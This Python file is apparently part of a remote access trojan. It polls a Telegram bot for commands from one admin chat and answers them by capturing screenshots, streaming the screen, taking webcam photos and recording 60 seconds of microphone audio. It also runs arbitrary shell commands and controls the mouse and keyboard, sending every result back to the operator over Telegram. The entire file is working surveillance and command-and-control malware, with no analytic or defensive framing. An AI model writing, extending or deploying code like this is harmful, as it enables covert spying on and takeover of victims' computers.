import time, os, threading
from common.config import ADMIN_CHAT_ID
from common.net import get_updates, send_message, send_document, send_photo
from client.rat import screen, camera, control, audio, shell
from client.rat.stream import ScreenStream

_last_offset = None
_stream: ScreenStream | None = None
_audio_lock = threading.Lock()

def run_tg_loop(hwid: str):
    global _last_offset
    while True:
        try:
            updates = get_updates(offset=_last_offset, timeout=25)
            for u in updates:
                _last_offset = u["update_id"] + 1
                _handle(u, hwid)
        except Exception:
            time.sleep(5)

def _handle(u, hwid):
    global _stream
    if "message" not in u:
        return
    msg = u["message"]
    chat_id = msg["chat"]["id"]
    text = msg.get("text", "")
    if chat_id != ADMIN_CHAT_ID:
        return

    if text.startswith("/screenshots"):
        for i in range(5):
            p = screen.screenshot()
            send_photo(p, f"frame {i}", chat_id=chat_id)
            time.sleep(1)
    elif text.startswith("/screenshot"):
        p = screen.screenshot()
        send_photo(p, "screenshot", chat_id=chat_id)
    elif text.startswith("/stream_start"):
        if _stream is None:
            _stream = ScreenStream(fps=5, chat_id=chat_id)
            _stream.start()
        send_message("stream started", chat_id=chat_id)
    elif text.startswith("/stream_stop"):
        if _stream:
            _stream.stop()
            _stream = None
        send_message("stream stopped", chat_id=chat_id)
    elif text.startswith("/camera"):
        p = camera.snap()
        if p:
            send_photo(p, "camera", chat_id=chat_id)
        else:
            send_message("camera unavailable", chat_id=chat_id)
    elif text.startswith("/audio"):
        # в отдельном потоке, чтобы не блокировать loop
        def _rec():
            if _audio_lock.acquire(blocking=False):
                try:
                    p = audio.record(60)
                    send_document(p, "audio 60s", chat_id=chat_id)
                finally:
                    _audio_lock.release()
        threading.Thread(target=_rec, daemon=True).start()
        send_message("recording 60s...", chat_id=chat_id)
    elif text.startswith("/shell "):
        out = shell.run(text[7:])
        send_message(f"<pre>{out[:3500]}</pre>", chat_id=chat_id)
    elif text.startswith("/cmd "):
        out = shell.run_cmd(text[5:])
        send_message(f"<pre>{out[:3500]}</pre>", chat_id=chat_id)
    elif text.startswith("/mouse "):
        parts = text[7:].split()
        if len(parts) >= 2:
            try:
                x, y = int(parts[0]), int(parts[1])
                click = parts[2] if len(parts) > 2 else None
                control.mouse(x, y, click=click)
            except ValueError:
                pass
    elif text.startswith("/key "):
        control.key(text[5:].strip())
    elif text.startswith("/type "):
        control.type_text(text[6:])
